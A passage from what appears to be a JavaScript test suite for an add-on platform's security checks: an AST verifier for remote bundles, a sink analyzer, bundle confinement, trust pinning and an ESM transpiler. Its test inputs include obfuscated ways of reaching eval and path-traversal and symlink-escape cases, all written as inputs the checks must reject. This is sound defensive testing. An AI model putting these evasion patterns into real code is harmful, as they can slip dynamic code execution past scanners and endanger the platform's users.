      `(function(d) { const rt = globalThis.__addonHostRemoteRuntime; if (!rt || typeof rt.notAllowed !== 'function') { return; } rt.registerAddon(d); })(${validDesc});`,
      // Invalid rt ternary alternate (not null)
      `(function(d) { const rt = typeof globalThis !== 'undefined' ? globalThis.__addonHostRemoteRuntime : {}; if (!rt) { return; } rt.registerAddon(d); })(${validDesc});`,
      // Invalid boot warn argument (raw param object instead of literal/reason/error)
      `(function(d) { const rt = globalThis.__addonHostRemoteRuntime; if (!rt) { return; } rt.registerAddon(d); Promise.resolve(rt.bootRemoteWebHost()).then(function(res) { if (typeof console !== 'undefined' && typeof console.warn === 'function') { console.warn(res); } }); })(${validDesc});`,
      // Invalid boot callback callee (console.log instead of console.warn)
      `(function(d) { const rt = globalThis.__addonHostRemoteRuntime; if (!rt) { return; } rt.registerAddon(d); Promise.resolve(rt.bootRemoteWebHost()).then(function(res) { if (typeof console !== 'undefined' && typeof console.warn === 'function') { console.log('[x]'); } }); })(${validDesc});`,
      // Invalid boot callback statement (variable declaration instead of call)
      `(function(d) { const rt = globalThis.__addonHostRemoteRuntime; if (!rt) { return; } rt.registerAddon(d); Promise.resolve(rt.bootRemoteWebHost()).then(function(res) { if (typeof console !== 'undefined' && typeof console.warn === 'function') { const k = 1; } }); })(${validDesc});`,
      // Outer FunctionDeclaration / ClassDeclaration lexical capture
      `(function(d) { function outerLeak() {} class OuterCls {} const rt = globalThis.__addonHostRemoteRuntime; if (!rt) { return; } rt.registerAddon(d); })({
        pluginMeta: { pluginId: "com.ex.leak" },
        entryKey: "index.js",
        registerModules: function(defineJs, defineJson) {
          defineJs("index.js", function(${REMOTE_PARAM_STR}) {
            module.exports = function() { return [outerLeak, OuterCls]; };
          });
        }
      });`,
    ];
    for (const src of badWrappers) {
      const res = verifyRemoteBundleAst(src);
      assert.equal(res.ok, false, `Expected AST rejection for wrapper: ${src.slice(0, 90)}`);
    }
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-25: renderer-bundle-snapshot enforces realpath confinement escape, mainHook realpath overlap, mid-read size growth, and statVector realpath errors', () => {
  const tmpDir = makeTempDir('extenra-v6-snap2-');
  const origRealpath = fs.realpathSync;
  const origRead = fs.readSync;
  try {
    const pluginDir = path.join(tmpDir, 'p2');
    fs.mkdirSync(path.join(pluginDir, 'src', 'sub'), { recursive: true });
    fs.mkdirSync(path.join(pluginDir, 'main'), { recursive: true });
    fs.writeFileSync(path.join(pluginDir, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(path.join(pluginDir, 'src', 'sub', 'helper.js'), 'exports.x = 1;\n', 'utf8');
    fs.writeFileSync(path.join(pluginDir, 'main', 'hook.js'), 'module.exports = () => {};\n', 'utf8');
    const spec = { rootDir: 'src', entryFile: 'index.js', format: 'cjs' };
    const realIndex = origRealpath.call(fs, path.join(pluginDir, 'src', 'index.js'));
    const realSub = origRealpath.call(fs, path.join(pluginDir, 'src', 'sub'));
    const realHook = origRealpath.call(fs, path.join(pluginDir, 'main', 'hook.js'));

    // 1. mainHookScript resolving via realpath into rendererBundleRoot fails closed
    fs.realpathSync = (p, opts) => {
      if (path.basename(String(p)) === 'hook.js') {
        return realIndex;
      }
      return origRealpath.call(fs, p, opts);
    };
    assert.throws(
      () => snapshotRendererBundleInMemory(pluginDir, spec, { mainHookScript: 'main/hook.js' }),
      /ERR_RENDERER_BUNDLE_OVERLAP_FORBIDDEN/
    );
    fs.realpathSync = origRealpath;

    // 2. Entry realpath escaping bundle root fails closed
    fs.realpathSync = (p, opts) => {
      if (path.basename(String(p)) === 'helper.js') {
        return realHook;
      }
      return origRealpath.call(fs, p, opts);
    };
    assert.throws(() => snapshotRendererBundleInMemory(pluginDir, spec), /ERR_BUNDLE_SYMLINK_ESCAPE/);
    fs.realpathSync = origRealpath;

    // 3. computeBundleStatVector returns null when subdirectory realpathSync throws
    fs.realpathSync = (p, opts) => {
      if (path.resolve(String(p)).toLowerCase() === realSub.toLowerCase()) {
        throw new Error('EACCES');
      }
      return origRealpath.call(fs, p, opts);
    };
    assert.equal(computeBundleStatVector(pluginDir, spec), null);
    fs.realpathSync = origRealpath;

    // 4. Mid-read file growth exceeding 512 KiB budget triggers ERR_BUNDLE_SIZE_LIMIT_EXCEEDED
    let grewOnce = false;
    fs.readSync = (fd, buf, offset, length, position) => {
      if (!grewOnce && length >= 1024) {
        grewOnce = true;
        buf.fill(65, offset, offset + length);
        return length;
      }
      return origRead.call(fs, fd, buf, offset, length, position);
    };
    assert.throws(() => snapshotRendererBundleInMemory(pluginDir, spec), /ERR_BUNDLE_SIZE_LIMIT_EXCEEDED/);
    fs.readSync = origRead;
  } finally {
    fs.realpathSync = origRealpath;
    fs.readSync = origRead;
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-26: js-sink-analyzer enforces overflow array map/reduce/filter, >64-key export mutation, and standalone analyzeEstreeProgram lexical-this fallback', () => {
  const { analyzeEstreeProgram } = require('../../packages/sdk/src/js-sink-analyzer');

  // 1. >48-item array passed to reduce / reduceRight / map / filter triggers overflow fail-closed
  const arr55 = JSON.stringify(Array.from({ length: 55 }, (_, i) => (i === 52 ? 'eval' : `k${i}`)));
  assert.equal(
    agAddonCli.scanUnsafeSinksAst(`const a = ${arr55}; const r = a.reduce((acc, x) => x, ""); globalThis[r]("1");`).ok,
    false
  );
  assert.equal(
    agAddonCli.scanUnsafeSinksAst(`const a = ${arr55}; const r = a.reduceRight((acc, x) => x, ""); globalThis[r]("1");`).ok,
    false
  );
  assert.equal(
    agAddonCli.scanUnsafeSinksAst(`const a = ${arr55}; const m = a.map((x) => x); globalThis[m[52]]("1");`).ok,
    false
  );
  assert.equal(
    agAddonCli.scanUnsafeSinksAst(`const a = ${arr55}; const f = a.filter((x) => x === "eval"); globalThis[f[0]]("1");`).ok,
    false
  );

  // 2. Empty array reduce with initial value propagates initial sink string
  assert.equal(
    agAddonCli.scanUnsafeSinksAst(`const r = [].reduce((acc, x) => acc + x, "eval"); globalThis[r]("1");`).ok,
    false
  );

  // 3. Cross-module >64-key exported object mutation hits mergeIntoExportPathTarget objOverflow slot
  const bigExportInit = Array.from({ length: 68 }, (_, i) => `exports.p${i} = "ok";`).join('\n');
  const bigExportMut = analyzeModuleGraph(
    new Map([
      ['big.js', bigExportInit],
      ['mut.js', 'const b = require("./big"); b.extraKey = "eval"; exports.ok = 1;'],
      ['index.js', 'const b = require("./big"); require("./mut"); module.exports = () => globalThis[b.extraKey]("1");'],
    ]),
    'index.js'
  );
  assert.equal(bigExportMut.ok, false);

  // 4. Direct analyzeEstreeProgram without bundleCtx exercises standalone arrow/method lexical this fallback
  const directAst = acorn.parse(
    'const obj = { k: "eval", run() { const f = () => this.k; return f(); } }; globalThis[obj.run()]("1");',
    { ecmaVersion: 'latest', sourceType: 'script' }
  );
  const directRes = analyzeEstreeProgram(directAst);
  assert.equal(directRes.ok, false);
});

test('TC-V600-27: snapshot total-size >8 MiB limit, non-dir rootDir, and ag-addon --from-esm invalid bundle format/dir guards fail closed', () => {
  const tmpDir = makeTempDir('extenra-v6-lim2-');
  try {
    // 1. Total bundle size exceeding 8 MiB (eighteen 500 KiB files) fails closed
    const totDir = path.join(tmpDir, 'total-big');
    fs.mkdirSync(path.join(totDir, 'src'), { recursive: true });
    fs.writeFileSync(path.join(totDir, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    const chunk500k = `exports.pad = "${'a'.repeat(500 * 1024)}";\n`;
    for (let i = 0; i < 18; i += 1) {
      fs.writeFileSync(path.join(totDir, 'src', `big${i}.js`), chunk500k, 'utf8');
    }
    assert.throws(
      () => snapshotRendererBundleInMemory(totDir, { rootDir: 'src', entryFile: 'index.js', format: 'cjs' }),
      /ERR_BUNDLE_SIZE_LIMIT_EXCEEDED/
    );

    // 2. File in place of rootDir fails closed with ERR_BUNDLE_SYMLINK_ESCAPE
    const fileRootDir = path.join(tmpDir, 'file-root');
    fs.mkdirSync(fileRootDir, { recursive: true });
    fs.writeFileSync(path.join(fileRootDir, 'src'), 'not-a-dir', 'utf8');
    assert.throws(
      () => snapshotRendererBundleInMemory(fileRootDir, { rootDir: 'src', entryFile: 'index.js', format: 'cjs' }),
      /ERR_BUNDLE_SYMLINK_ESCAPE/
    );

    // 3. ag-addon --from-esm rejects manifest with non-cjs bundle format and non-dir rootDir conflict
    const badFmtProj = path.join(tmpDir, 'bad-fmt-esm');
    fs.mkdirSync(path.join(badFmtProj, 'esm'), { recursive: true });
    fs.writeFileSync(path.join(badFmtProj, 'esm', 'index.mjs'), 'export default function() {}\n', 'utf8');
    fs.writeFileSync(
      path.join(badFmtProj, 'addon-manifest.json'),
      JSON.stringify(
        createV4Manifest({
          entry: { rendererBundle: { rootDir: 'src', entryFile: 'index.js', format: 'esm' } },
        }),
        null,
        2
      ),
      'utf8'
    );
    const badFmtRes = agAddonCli.cmdBuildOrPack(badFmtProj, 'build', { fromEsm: 'esm' });
    assert.equal(badFmtRes.ok, false);

    // 4. ag-addon cmdBuildOrPack rejects missing mainHookScript file in normal CJS mode too
    const missHookProj = path.join(tmpDir, 'miss-hook-cjs');
    fs.mkdirSync(path.join(missHookProj, 'src'), { recursive: true });
    fs.writeFileSync(path.join(missHookProj, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(
      path.join(missHookProj, 'addon-manifest.json'),
      JSON.stringify(
        createV4Manifest({
          pluginId: 'com.ex.misshook',
          trustLevel: 'trusted',
          capabilities: ['renderer', 'mainHook'],
          entry: {
            rendererBundle: { rootDir: 'src', entryFile: 'index.js', format: 'cjs' },
            mainHookScript: 'main/absent.js',
          },
        }),
        null,
        2
      ),
      'utf8'
    );
    assert.equal(agAddonCli.cmdBuildOrPack(missHookProj, 'build').ok, false);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-28: ag-addon CLI option parser edges and trust-verifier readVerifiedRendererBundle failure boundaries fail closed', () => {
  const { readVerifiedRendererBundle } = require('../../src/runtime/main/trust-verifier');
  const tmpDir = makeTempDir('extenra-v6-tv-');
  try {
    // 1. ag-addon CLI option parser error paths (missing option values, duplicates, option-like dir arg, unknown cmd)
    assert.equal(agAddonCli.runSdkCli(['check', '--manifest']).ok, false);
    assert.equal(agAddonCli.runSdkCli(['check', '--manifest', '-bad']).ok, false);
    assert.equal(agAddonCli.runSdkCli(['check', '--manifest', 'a.json', '--manifest', 'b.json']).ok, false);
    assert.equal(agAddonCli.runSdkCli(['build', '--from-esm']).ok, false);
    assert.equal(agAddonCli.runSdkCli(['build', '--from-esm=-bad']).ok, false);
    assert.equal(agAddonCli.runSdkCli(['build', '-not-a-flag']).ok, false);

    // 2. trust-verifier readVerifiedRendererBundle: missing approval, SHA mismatch, missing bundle root, and valid match
    const plugDir = path.join(tmpDir, 'trusted-plug');
    fs.mkdirSync(path.join(plugDir, 'src'), { recursive: true });
    fs.writeFileSync(path.join(plugDir, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    const manifest = createV4Manifest({
      pluginId: 'com.ex.trustedv4',
      trustLevel: 'trusted',
      capabilities: ['renderer'],
    });
    const snap = snapshotRendererBundleInMemory(plugDir, manifest.entry.rendererBundle);

    const unapprovedRes = readVerifiedRendererBundle(plugDir, manifest, { schemaVersion: 2, approved: {} }, { strictTrustPolicy: true });
    assert.equal(unapprovedRes.ok, false);

    const badShaRes = readVerifiedRendererBundle(
      plugDir,
      manifest,
      {
        schemaVersion: 2,
        approved: {
          'com.ex.trustedv4': { rendererBundleSha256: '0'.repeat(64) },
        },
      },
      { strictTrustPolicy: true }
    );
    assert.equal(badShaRes.ok, false);

    const validRes = readVerifiedRendererBundle(
      plugDir,
      manifest,
      {
        schemaVersion: 2,
        approved: {
          'com.ex.trustedv4': { rendererBundleSha256: snap.bundleSha256 },
        },
      },
      { strictTrustPolicy: true }
    );
    assert.equal(validRes.ok, true);
    assert.equal(validRes.bundleSha256, snap.bundleSha256);

    const missingDirRes = readVerifiedRendererBundle(
      path.join(tmpDir, 'absent-plug'),
      manifest,
      {
        schemaVersion: 2,
        approved: {
          'com.ex.trustedv4': { rendererBundleSha256: snap.bundleSha256 },
        },
      },
      { strictTrustPolicy: true }
    );
    assert.equal(missingDirRes.ok, false);

    // 3. ag-addon --from-esm rejects hardlinked source file inside esm/
    const hlEsmProj = path.join(tmpDir, 'hl-esm-proj');
    fs.mkdirSync(path.join(hlEsmProj, 'esm'), { recursive: true });
    const esmIdx = path.join(hlEsmProj, 'esm', 'index.mjs');
    fs.writeFileSync(esmIdx, 'export default function() {}\n', 'utf8');
    const hlOutside = path.join(tmpDir, 'hl-outside.mjs');
    fs.linkSync(esmIdx, hlOutside);
    fs.writeFileSync(path.join(hlEsmProj, 'addon-manifest.json'), JSON.stringify(createV4Manifest(), null, 2), 'utf8');
    const hlEsmRes = agAddonCli.cmdBuildOrPack(hlEsmProj, 'build', { fromEsm: 'esm' });
    fs.unlinkSync(hlOutside);
    assert.equal(hlEsmRes.ok, false);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-29: ag-addon remote-web surface targeting, build-remote trustPolicyPath/allowUnpinnedTrusted, and static JSON AST literal guards', () => {
  const tmpDir = makeTempDir('extenra-v6-rwtrust-');
  try {
    // 1. ag-addon check & pack with remote-web hostSurfaces and nested subdirectories
    const rwProj = path.join(tmpDir, 'rw-proj');
    fs.mkdirSync(path.join(rwProj, 'src', 'sub'), { recursive: true });
    fs.writeFileSync(path.join(rwProj, 'src', 'sub', 'util.js'), 'exports.msg = "remote-ok";\n', 'utf8');
    fs.writeFileSync(
      path.join(rwProj, 'src', 'index.js'),
      'const u = require("./sub/util"); module.exports = (ctx) => { ctx.events.emit("rw:ok", { m: u.msg }); };\n',
      'utf8'
    );
    fs.writeFileSync(
      path.join(rwProj, 'addon-manifest.json'),
      JSON.stringify(
        createV4Manifest({
          pluginId: 'com.ex.rwsurf',
          compatibility: { surfaces: ['remote-web'] },
        }),
        null,
        2
      ),
      'utf8'
    );
    const rwCheck = agAddonCli.cmdCheck(rwProj);
    assert.equal(rwCheck.ok, true, `Expected remote-web check ok: ${JSON.stringify(rwCheck.errors)}`);
    const rwPack = agAddonCli.cmdBuildOrPack(rwProj, 'pack');
    assert.equal(rwPack.ok, true, `Expected remote-web pack ok: ${JSON.stringify(rwPack.errors)}`);

    // 2. buildAddonUserscript with trustLevel: trusted across policy approved, unapproved, corrupt policy, and allowUnpinnedTrusted true/false
    const trPlug = path.join(tmpDir, 'trusted-remote');
    fs.mkdirSync(path.join(trPlug, 'src'), { recursive: true });
    fs.writeFileSync(path.join(trPlug, 'src', 'index.js'), 'module.exports = (ctx) => { ctx.events.emit("ok", {}); };\n', 'utf8');
    const trManPath = path.join(trPlug, 'addon-manifest.json');
    const trManifest = createV4Manifest({
      pluginId: 'com.ex.trrem',
      trustLevel: 'trusted',
      permissions: { net: { httpsHosts: ['example.com'], localLoopback: [43123], userApprovedHttps: true } },
    });
    fs.writeFileSync(trManPath, JSON.stringify(trManifest, null, 2), 'utf8');
    const trSnap = snapshotRendererBundleInMemory(trPlug, trManifest.entry.rendererBundle);

    const goodPolicyPath = path.join(tmpDir, 'trust-good.json');
    fs.writeFileSync(
      goodPolicyPath,
      JSON.stringify({ schemaVersion: 2, approved: { 'com.ex.trrem': { rendererBundleSha256: trSnap.bundleSha256 } } }),
      'utf8'
    );
    const badPolicyPath = path.join(tmpDir, 'trust-bad.json');
    fs.writeFileSync(badPolicyPath, '{corrupt', 'utf8');
    const emptyPolicyPath = path.join(tmpDir, 'trust-empty.json');
    fs.writeFileSync(emptyPolicyPath, JSON.stringify({ schemaVersion: 2, approved: {} }), 'utf8');

    const baseOpts = {
      manifestPath: trManPath,
      pluginDir: trPlug,
      hostLibUrl: 'https://example.invalid/host.js',
      hostLibSha256: 'a'.repeat(64),
    };
    const pinnedRes = buildAddonUserscript({ ...baseOpts, targetDir: path.join(tmpDir, 'out-pin'), trustPolicyPath: goodPolicyPath });
    assert.equal(pinnedRes.buildManifest.trustPinned, true);

    assert.throws(
      () => buildAddonUserscript({ ...baseOpts, targetDir: path.join(tmpDir, 'out-corrupt'), trustPolicyPath: badPolicyPath }),
      /ERR_ADDON_TRUST_NOT_APPROVED/
    );
    assert.throws(
      () => buildAddonUserscript({ ...baseOpts, targetDir: path.join(tmpDir, 'out-unapp'), trustPolicyPath: emptyPolicyPath }),
      /ERR_ADDON_TRUST_NOT_APPROVED/
    );

    const unpinnedDemoted = buildAddonUserscript({ ...baseOpts, targetDir: path.join(tmpDir, 'out-demote'), allowUnpinnedTrusted: false });
    assert.equal(unpinnedDemoted.buildManifest.trustPinned, false);
    const unpinnedAllowed = buildAddonUserscript({ ...baseOpts, targetDir: path.join(tmpDir, 'out-allow'), allowUnpinnedTrusted: true });
    assert.equal(unpinnedAllowed.buildManifest.trustPinned, true);

    // 3. verifyRemoteBundleAst static JSON literal guards: spread in array, duplicate keys in object, computed nested key, >64 depth
    const validReg = `function(defineJs, defineJson) {
      'use strict';
      defineJs("index.js", function(${REMOTE_PARAM_STR}) {
        'use strict';
        module.exports = function() {};
      });
    }`;
    const wrapMeta = (metaExpr) => `
      (function(d) {
        'use strict';
        const rt = globalThis.__addonHostRemoteRuntime;
        if (!rt) { return; }
        rt.registerAddon(d);
      })({ pluginMeta: ${metaExpr}, entryKey: "index.js", registerModules: ${validReg} });
    `;
    assert.equal(verifyRemoteBundleAst(wrapMeta('{ a: [...[1]] }')).ok, false);
    assert.equal(verifyRemoteBundleAst(wrapMeta('{ a: 1, a: 2 }')).ok, false);
    assert.equal(verifyRemoteBundleAst(wrapMeta('{ ["k"]: 1 }')).ok, false);
    let deepObj = '1';
    for (let i = 0; i < 66; i += 1) deepObj = `{ n: ${deepObj} }`;
    assert.equal(verifyRemoteBundleAst(wrapMeta(deepObj)).ok, false);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-30: esm-cjs-transpiler enforces import specifiers, class/scope tracking, destructuring, and forbidden ESM constructs', () => {
  const files = new Set(['index.mjs', 'dep.mjs', 'data.json', 'sub/child.mjs']);

  // 1. Valid complex patterns: class decl, export class, export default class, static block, property this,
  //    try/catch param shadowing, for-in/for-of local decl, nested destructuring with defaults/rest, JSON default re-export, BOM
  const validComplex = [
    '\uFEFFimport depDefault, { a as aliasA } from "./dep.mjs";',
    'export { default as cfg } from "./data.json";',
    'export { aliasB as renamedB } from "./dep.mjs";',
    'const { x: [first = 1, ...restArr], ...restObj } = depDefault;',
    'class InternalHelper {',
    '  fieldVal = this.compute();',
    '  static { const blockScoped = 1; void blockScoped; }',
    '  compute() { return aliasA; }',
    '}',
    'export class PublicWidget extends InternalHelper {',
    '  run(items, mapObj) {',
    '    let localVar = 0;',
    '    for (const k in mapObj) { localVar += k.length; }',
    '    for (const v of items) { localVar += Number(v || 0); }',
    '    try { throw new Error("probe"); } catch ({ message }) { return String(message) + String(localVar); }',
    '  }',
    '}',
    'export const summary = { first, restArr, restObj };',
    'export default class DefaultEntry { static tag() { return "ok"; } }',
  ].join('\n');
  const okOut = transpileSingleEsmModule(validComplex, 'index.mjs', files, acorn);
  assert.match(okOut.cjsSource, /exports\.PublicWidget = PublicWidget;/);
  assert.match(okOut.cjsSource, /exports\.default = DefaultEntry;/);
  assert.match(okOut.cjsSource, /exports\.cfg = require\("\.\/data\.json"\);/);
  assert.equal(okOut.deps.has('dep.mjs'), true);
  assert.equal(okOut.deps.has('data.json'), true);

  // 2. Relative resolution from nested subdir ('sub/child.mjs' -> '../dep.mjs')
  const nestedOut = transpileSingleEsmModule('import { a } from "../dep.mjs"; export const out = a;', 'sub/child.mjs', files, acorn);
  assert.equal(nestedOut.deps.has('dep.mjs'), true);

  // 3. Reject unsafe/invalid import specifiers and JSON named re-export
  assert.throws(
    () => transpileSingleEsmModule('import x from "pkg";', 'index.mjs', files, acorn),
    /non-relative-specifier/
  );
  assert.throws(
    () => transpileSingleEsmModule('import x from "./dep\\\\a.mjs";', 'index.mjs', files, acorn),
    /unsafe-specifier/
  );
  assert.throws(
    () => transpileSingleEsmModule('import x from "./dep";', 'index.mjs', files, acorn),
    /missing-explicit-extension/
  );
  assert.throws(
    () => transpileSingleEsmModule('import x from "../../escape.mjs";', 'sub/child.mjs', files, acorn),
    /specifier-escapes-root/
  );
  assert.throws(
    () => transpileSingleEsmModule('import x from "./missing.mjs";', 'index.mjs', files, acorn),
    /unresolved-import/
  );
  assert.throws(
    () => transpileSingleEsmModule('export { named } from "./data.json";', 'index.mjs', files, acorn),
    /json-named-reexport-forbidden/
  );

  // 4. Reject forbidden ESM features and mutable/mutated/dangerous/reserved bindings
  const forbiddenCases = [
    ['export * from "./dep.mjs";', /export-all-forbidden/],
    ['const p = import("./dep.mjs");', /dynamic-import-forbidden/],
    ['const u = import.meta.url;', /import-meta-forbidden/],
    ['const r = await Promise.resolve(1);', /top-level-await-forbidden/],
    ['const t = this;', /top-level-this-forbidden/],
    ['const require = 1;', /forbidden-top-level-binding/],
    ['export const __proto__ = 1;', /dangerous-export-name/],
    ['export let mutableVal = 1;', /mutable-export-var/],
    ['export function fnA() {} fnA = 2;', /mutated-export-binding/],
    ['export default class MutDef {} MutDef = null;', /mutated-default-export/],
    ['let x = 1; export { x };', /mutable-or-undeclared-export/],
    ['function f() {} for (f of [1]) {} export { f };', /mutated-export-binding/],
    ['const bad = {;', /parse-error/],
  ];
  for (const [src, re] of forbiddenCases) {
    assert.throws(() => transpileSingleEsmModule(src, 'index.mjs', files, acorn), re, `Expected rejection for: ${src}`);
  }
});

test('TC-V600-31: manifest-validator enforces rendererBundle static spec and on-disk confinement boundaries', () => {
  // 1. Static spec rejections
  assert.equal(validateRendererBundleStaticSpec(null).reason, 'ERR_MISSING_RENDERER_ENTRY');
  assert.equal(validateRendererBundleStaticSpec([]).reason, 'ERR_MISSING_RENDERER_ENTRY');
  assert.equal(
    validateRendererBundleStaticSpec({ rootDir: 'src', entryFile: 'index.js', format: 'esm' }).reason,
    'ERR_MANIFEST_SCHEMA_INVALID'
  );
  assert.equal(
    validateRendererBundleStaticSpec({ rootDir: 'data/sub', entryFile: 'index.js', format: 'cjs' }).reason,
    'ERR_RENDERER_BUNDLE_OVERLAP_FORBIDDEN'
  );
  assert.equal(
    validateRendererBundleStaticSpec({ rootDir: 'node_modules/pkg', entryFile: 'index.js', format: 'cjs' }).reason,
    'ERR_BUNDLE_UNSAFE_PATH'
  );
  assert.equal(
    validateRendererBundleStaticSpec({ rootDir: './.', entryFile: 'index.js', format: 'cjs' }).reason,
    'ERR_BUNDLE_UNSAFE_PATH'
  );
  assert.equal(
    validateRendererBundleStaticSpec({ rootDir: 'src', entryFile: 'e\u0301.js', format: 'cjs' }).reason,
    'ERR_BUNDLE_UNSAFE_PATH'
  );
  assert.equal(
    validateRendererBundleStaticSpec({ rootDir: 'src', entryFile: 'index.txt', format: 'cjs' }).reason,
    'ERR_BUNDLE_UNSAFE_PATH'
  );
  assert.equal(
    validateRendererBundleStaticSpec({ rootDir: 'src', entryFile: 'widget.test.js', format: 'cjs' }).reason,
    'ERR_BUNDLE_UNSAFE_PATH'
  );
  assert.equal(
    validateRendererBundleStaticSpec({
      rootDir: 'src',
      entryFile: 'index.js',
      format: 'cjs',
      excludeDirs: 'not-array',
    }).reason,
    'ERR_MANIFEST_SCHEMA_INVALID'
  );
  assert.equal(
    validateRendererBundleStaticSpec({
      rootDir: 'src',
      entryFile: 'index.js',
      format: 'cjs',
      excludeDirs: Array.from({ length: 17 }, (_, i) => `d${i}`),
    }).reason,
    'ERR_MANIFEST_SCHEMA_INVALID'
  );
  assert.equal(
    validateRendererBundleStaticSpec({
      rootDir: 'src',
      entryFile: 'index.js',
      format: 'cjs',
      excludeDirs: ['sub/*'],
    }).reason,
    'ERR_BUNDLE_UNSAFE_PATH'
  );
  assert.equal(
    validateRendererBundleStaticSpec({
      rootDir: 'src',
      entryFile: 'sub/index.js',
      format: 'cjs',
      excludeDirs: ['sub'],
    }).reason,
    'ERR_BUNDLE_UNSAFE_PATH'
  );
  assert.equal(
    validateRendererBundleStaticSpec({ rootDir: 'src', entryFile: 'index.js', format: 'cjs' }, 'src/hook.js').reason,
    'ERR_RENDERER_BUNDLE_OVERLAP_FORBIDDEN'
  );

  // 2. On-disk confinement checks via validateAddonManifest + node fsPort
  const tmpDir = makeTempDir('extenra-v600-mv-');
  const fsPort = createNodeFileSystemPort();
  try {
    const rootDir = path.join(tmpDir, 'plugins');
    const outsideDir = path.join(tmpDir, 'outside');
    const pluginId = 'com.ex.mvconf';
    const pluginDir = path.join(rootDir, pluginId);
    fs.mkdirSync(path.join(pluginDir, 'src'), { recursive: true });
    fs.mkdirSync(outsideDir, { recursive: true });
    const manifest = createV4Manifest({ pluginId });

    // Missing entry file
    const missingEntryRes = validateAddonManifest(manifest, { pluginsRootDir: rootDir, fsPort, checkFilesExist: true });
    assert.equal(missingEntryRes.ok, false);
    assert.equal(missingEntryRes.reason, 'ERR_BUNDLE_MODULE_NOT_FOUND');

    // Missing bundle root
    const missingRootMan = createV4Manifest({
      pluginId,
      entry: { rendererBundle: { rootDir: 'absent', entryFile: 'index.js', format: 'cjs' } },
    });
    const missingRootRes = validateAddonManifest(missingRootMan, { pluginsRootDir: rootDir, fsPort, checkFilesExist: true });
    assert.equal(missingRootRes.ok, false);
    assert.equal(missingRootRes.reason, 'ERR_BUNDLE_ROOT_NOT_FOUND');

    // Stubbed realpath escape outside pluginsRootDir -> ERR_PLUGIN_DIR_SYMLINK_ESCAPE
    fs.writeFileSync(path.join(pluginDir, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    const realPluginDir = fs.realpathSync(pluginDir);
    const realOutsideDir = fs.realpathSync(outsideDir);
    const escapePort = {
      ...fsPort,
      realpathSync: (p) => (fs.realpathSync(p) === realPluginDir ? realOutsideDir : fs.realpathSync(p)),
    };
    const escapeRootRes = validateAddonManifest(manifest, {
      pluginsRootDir: rootDir,
      fsPort: escapePort,
      checkFilesExist: true,
    });
    assert.equal(escapeRootRes.ok, false);
    assert.equal(escapeRootRes.reason, 'ERR_PLUGIN_DIR_SYMLINK_ESCAPE');

    // Stubbed symlink on entry segment -> ERR_BUNDLE_SYMLINK_ESCAPE
    const symPort = {
      ...fsPort,
      isSymbolicLinkSync: (p) => path.basename(p) === 'index.js',
    };
    const symEntryRes = validateAddonManifest(manifest, {
      pluginsRootDir: rootDir,
      fsPort: symPort,
      checkFilesExist: true,
    });
    assert.equal(symEntryRes.ok, false);
    assert.equal(symEntryRes.reason, 'ERR_BUNDLE_SYMLINK_ESCAPE');

    // Stubbed symlink on bundleRoot segment -> ERR_BUNDLE_SYMLINK_ESCAPE
    const symRootPort = {
      ...fsPort,
      isSymbolicLinkSync: (p) => path.basename(p) === 'src',
    };
    const symRootRes = validateAddonManifest(manifest, {
      pluginsRootDir: rootDir,
      fsPort: symRootPort,
      checkFilesExist: true,
    });
    assert.equal(symRootRes.ok, false);
    assert.equal(symRootRes.reason, 'ERR_BUNDLE_SYMLINK_ESCAPE');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-32: renderer-bundle-snapshot enforces root validation, excludes, skipped extensions, file count/size limits, and JSON safety', () => {
  const tmpDir = makeTempDir('extenra-v600-snap-');
  try {
    // 1. Invalid roots / format / data overlap / missing directories
    assert.throws(
      () => snapshotRendererBundleInMemory('', { rootDir: 'src', entryFile: 'index.js', format: 'cjs' }),
      /ERR_BUNDLE_UNSAFE_PATH/
    );
    assert.throws(
      () => snapshotRendererBundleInMemory(tmpDir, { rootDir: 'src', entryFile: 'index.js', format: 'esm' }),
      /ERR_BUNDLE_UNSAFE_PATH/
    );
    assert.throws(
      () => snapshotRendererBundleInMemory(tmpDir, { rootDir: 'src\\bad', entryFile: 'index.js', format: 'cjs' }),
      /ERR_BUNDLE_UNSAFE_PATH/
    );
    assert.throws(
      () => snapshotRendererBundleInMemory(tmpDir, { rootDir: 'data/sub', entryFile: 'index.js', format: 'cjs' }),
      /ERR_RENDERER_BUNDLE_OVERLAP_FORBIDDEN/
    );
    assert.throws(
      () => snapshotRendererBundleInMemory(path.join(tmpDir, 'nope'), { rootDir: 'src', entryFile: 'index.js', format: 'cjs' }),
      /ERR_BUNDLE_ROOT_NOT_FOUND/
    );
    assert.throws(
      () => snapshotRendererBundleInMemory(tmpDir, { rootDir: 'missing-src', entryFile: 'index.js', format: 'cjs' }),
      /ERR_BUNDLE_ROOT_NOT_FOUND/
    );
    assert.throws(
      () => snapshotRendererBundleInMemory(tmpDir, { rootDir: 'CON', entryFile: 'index.js', format: 'cjs' }),
      /ERR_BUNDLE_UNSAFE_PATH/
    );

    // 2. Excludes (node_modules + nested excludeDirs), test/spec/non-js skip, valid JSON
    const exclPlug = path.join(tmpDir, 'excl-plug');
    fs.mkdirSync(path.join(exclPlug, 'src', 'node_modules', 'pkg'), { recursive: true });
    fs.mkdirSync(path.join(exclPlug, 'src', 'ignored', 'deep'), { recursive: true });
    fs.writeFileSync(path.join(exclPlug, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(path.join(exclPlug, 'src', 'widget.spec.js'), 'throw new Error("skip");\n', 'utf8');
    fs.writeFileSync(path.join(exclPlug, 'src', 'readme.txt'), 'ignored text\n', 'utf8');
    fs.writeFileSync(path.join(exclPlug, 'src', 'node_modules', 'pkg', 'dep.js'), 'module.exports = 1;\n', 'utf8');
    fs.writeFileSync(path.join(exclPlug, 'src', 'ignored', 'deep', 'x.js'), 'module.exports = 2;\n', 'utf8');
